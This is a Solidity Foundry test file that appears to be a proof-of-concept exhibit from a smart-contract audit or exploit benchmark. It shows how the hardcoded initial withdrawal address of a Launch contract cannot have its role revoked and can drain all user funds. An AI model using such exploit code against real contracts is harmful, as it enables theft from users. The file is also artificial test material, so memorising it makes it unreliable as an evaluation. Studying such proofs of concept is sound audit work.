// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L09b1_r4 is ExhibitHarness {
    function _setup() internal {
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
        vm.startPrank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);
        vm.stopPrank();
        vm.startPrank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // The initial withdrawal address (hardcoded at initialization) is treated
        // as the attacker: it holds WITHDRAWAL_ROLE and its role admin is itself,
        // so nobody can revoke it.
        address attacker = testWithdrawalAddress;
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertTrue(withdrawable > 0, "nothing to steal");

        // Interleaved: admin first tries to grant/replace the withdrawal role -> impossible
        vm.startPrank(admin.addr);
        try launch.grantRole(launch.WITHDRAWAL_ROLE(), address(0xBEEF)) {
            assertTrue(false, "admin could grant withdrawal role");
        } catch {}
        vm.stopPrank();

        // Attacker (initial withdrawal address) drains all user funds irreversibly
        vm.startPrank(attacker);
        launch.withdraw(address(currency), withdrawable);
        vm.stopPrank();

        assertEq(currency.balanceOf(attacker), withdrawable, "no stolen funds");
        assertEq(launch.getWithdrawableAmountByCurrency(address(currency)), 0, "drained");
    }
}
